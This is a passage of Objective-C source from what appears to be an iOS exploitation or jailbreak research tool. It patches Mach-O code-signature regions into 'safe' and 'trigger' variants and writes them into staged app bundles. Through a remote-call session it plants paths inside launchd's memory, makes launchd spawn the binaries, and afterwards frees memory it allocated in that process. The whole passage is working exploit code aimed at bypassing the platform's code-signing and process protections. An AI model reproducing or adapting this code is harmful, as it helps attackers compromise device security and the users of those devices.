            NSDictionary *saSafeProf = profVariants.count >= 1 ? profVariants[0] : nil;
            NSDictionary *saTrigProf = profVariants.count >= 2 ? profVariants[1] : nil;
            if (saSafeProf && saTrigProf && csVariants.count >= 2) {
                NSDictionary *csS = csVariants[0], *csT = csVariants[1];
                if ([csS[@"fits"] boolValue] && [csT[@"fits"] boolValue]) {
                    NSData *pS = KPXT6PatchMachoCSRegion(srcMacho, csS[@"sb"], csDataOff, csDataSize, NULL);
                    NSData *pT = KPXT6PatchMachoCSRegion(srcMacho, csT[@"sb"], csDataOff, csDataSize, NULL);
                    if (pS && pT) {
                        [cRuns addObject:@{@"label": @"both-sa-SAFE", @"kind": @"SAFE", @"trigger": @NO, @"execData": pS, @"prov": saSafeProf[@"cms"]}];
                        [cRuns addObject:@{@"label": @"both-sa-TRIG", @"kind": @"TRIG", @"trigger": @YES, @"execData": pT, @"prov": saTrigProf[@"cms"]}];
                    }
                }
            }

            NSUInteger cSpawnOK = 0, cDone = 0, cSafe = 0, cTrig = 0;
            BOOL ldBroken = NO;
            uint64_t extraArgs[1] = { childArgAddr };

            for (NSUInteger ri = 0; ri < cRuns.count; ri++) {
                @autoreleasepool {
                    if (ldBroken || !ls.havePending) {
                        ldBroken = YES;
                        break;
                    }
                    NSDictionary *it = cRuns[ri];
                    NSString *label = it[@"label"];
                    NSData *execData = it[@"execData"];
                    NSData *prov = it[@"prov"];
                    KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fc_prep label=%@ idx=%lu/%lu kind=%@", label, (unsigned long)ri, (unsigned long)cRuns.count, it[@"kind"]]);

                    NSString *bDir = [workRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"D%lu.app", (unsigned long)ri]];
                    KPXT_LdMkdirChmod(&ldCtx, bDir, 0755, ioRep);
                    NSString *execPath = [bDir stringByAppendingPathComponent:execName];
                    NSString *pPath = [bDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
                    NSString *iPath = [bDir stringByAppendingPathComponent:@"Info.plist"];

                    KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
                    [execData writeToFile:stageExecLocal atomically:YES];
                    [prov writeToFile:stageProfLocal atomically:YES];

                    BOOL execOK = KPXT_LdCopyDataFile(&ldCtx, stageExecLocal, execPath, execData.length, ioRep);
                    BOOL provOK = KPXT_LdCopyDataFile(&ldCtx, stageProfLocal, pPath, prov.length, ioRep);
                    BOOL infoOK = KPXT_LdCopyDataFile(&ldCtx, stageInfoLocal, iPath, infoData.length, ioRep);
                    KPXT4_LdChmod(&ldCtx, execPath, 0755, ioRep);
                    KPXT4_LdChmod(&ldCtx, pPath, 0644, ioRep);
                    KPXT4_LdChmod(&ldCtx, iPath, 0644, ioRep);
                    KPXT6FlushBuf(ioRep);

                    if (!(execOK && provOK && infoOK)) {
                        KPXT4Out(report, @"[%@] fresh-copy setup failed exec=%d prov=%d info=%d — skipping spawn (no hardlink fallback)",
                                 label, execOK, provOK, infoOK);
                        continue;
                    }

                    KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fc_spawn label=%@ kind=%@ execLen=%lu provLen=%lu",
                                          label, it[@"kind"], (unsigned long)execData.length, (unsigned long)prov.length]);
                    BOOL planted = KPRPlantString(&ls, setjmpFn, pathAddr, execPath.UTF8String, srep, "txm62.exec_path");
                    KPXT6FlushBuf(srep);
                    KPRSpawnResult sr = (KPRSpawnResult){0};
                    sr.spawnRet = -999;
                    NSMutableString *wrep = [[NSMutableString alloc] init];
                    if (planted) {
                        KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf, pathAddr, extraArgs, 1,
                                                  docsDir, [NSString stringWithFormat:@"c%lu", (unsigned long)ri],
                                                  1500, YES, &sr, wrep);
                    }
                    KPXT6FlushBuf(wrep);
                    cDone++;
                    int st = sr.waitStatus & 0xffff;
                    int termsig = st & 0x7f;
                    if (sr.spawnRet == 0) cSpawnOK++;
                    if ([it[@"trigger"] boolValue]) cTrig++; else cSafe++;
                    NSString *co = sr.childOutput;
                    NSString *coShort = co.length ? [co substringToIndex:MIN(co.length, (NSUInteger)160)] : @"";
                    coShort = [coShort stringByReplacingOccurrencesOfString:@"\n" withString:@" | "];
                    KPXT4Out(report, @"[%@] fresh-copy launchd spawn: called=%d ret=%d pid=%d haveWait=%d st=0x%x termsig=%d running=%d pending=%d childOut=%@",
                             label, sr.called, sr.spawnRet, (int)sr.childPid, sr.haveWait,
                             (unsigned)st, termsig, sr.stillRunning, ls.havePending, coShort);
                    KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fc_done label=%@ ret=%d st=0x%x", label, sr.spawnRet, (unsigned)st]);
                    if (ls.havePending) {
                        KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
                        KPXT4_LdUnlink(&ldCtx, pPath, ioRep);
                        KPXT4_LdUnlink(&ldCtx, iPath, ioRep);
                        KPXT6FlushBuf(ioRep);
                    }
                    if (!planted || !sr.called || !ls.havePending) {
                        ldBroken = YES;
                        KPXT4Out(report, @"[%@] RemoteCall session anomaly — stopping loop for clean restore", label);
                    }
                }
            }

            NSString *verdict = (!ldBroken && cDone == cRuns.count) ? @"V63_MATRIX_COMPLETE_NO_REBOOT" : @"V63_MATRIX_STOPPED_OR_BROKEN";
            KPXT4Out(report, @"Summary: FA_calls=2 FB_items csVariants=%lu profVariants=%lu cRuns=%lu cDone=%lu cSpawnOK=%lu cSafe=%lu cTrig=%lu ldBroken=%d",
                     (unsigned long)csVariants.count, (unsigned long)profVariants.count,
                     (unsigned long)cRuns.count, (unsigned long)cDone, (unsigned long)cSpawnOK,
                     (unsigned long)cSafe, (unsigned long)cTrig, ldBroken);
            KPXT4Out(report, @"VERDICT: %@", verdict);
            self.statusSummary = [NSString stringWithFormat:@"cRuns=%lu/%lu spawnOK=%lu trig=%lu broken=%d",
                                  (unsigned long)cDone, (unsigned long)cRuns.count,
                                  (unsigned long)cSpawnOK, (unsigned long)cTrig, ldBroken];
            self.lastRunPassed = NO;
            [KPLog.shared clearBreadcrumb];
            KPXT4SetDurableStage([NSString stringWithFormat:@"v63_module_completed verdict=%@", verdict]);
            return report;
        } @finally {
            KPXT6FlushBuf(srep);
            if (lsStarted && ls.active) {
                if (lbuf && ls.havePending) {
                    uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), ldFnAdjust);
                    uint64_t fa[1] = { lbuf };
                    uint64_t fr = 0;
                    NSMutableString *frep = [[NSMutableString alloc] init];
                    KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, frep, "txm62.free");
                    KPXT6FlushBuf(frep);
                    lbuf = 0;
                }
                NSMutableString *srep2 = [[NSMutableString alloc] init];
                BOOL clean = KPRSessionStop(&ls, srep2, "txm62-ld");
                lsStarted = NO;
                KPXT4Out(report, @"launchd session stop restore: clean=%d", clean);
                KPXT6FlushBuf(srep2);
            }
            unlink([docsDir stringByAppendingPathComponent:@"txm62_stage_exec.bin"].fileSystemRepresentation);
            unlink([docsDir stringByAppendingPathComponent:@"txm62_stage_prof.bin"].fileSystemRepresentation);
            unlink([docsDir stringByAppendingPathComponent:@"txm62_ld_sb.bin"].fileSystemRepresentation);
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }
}

@end
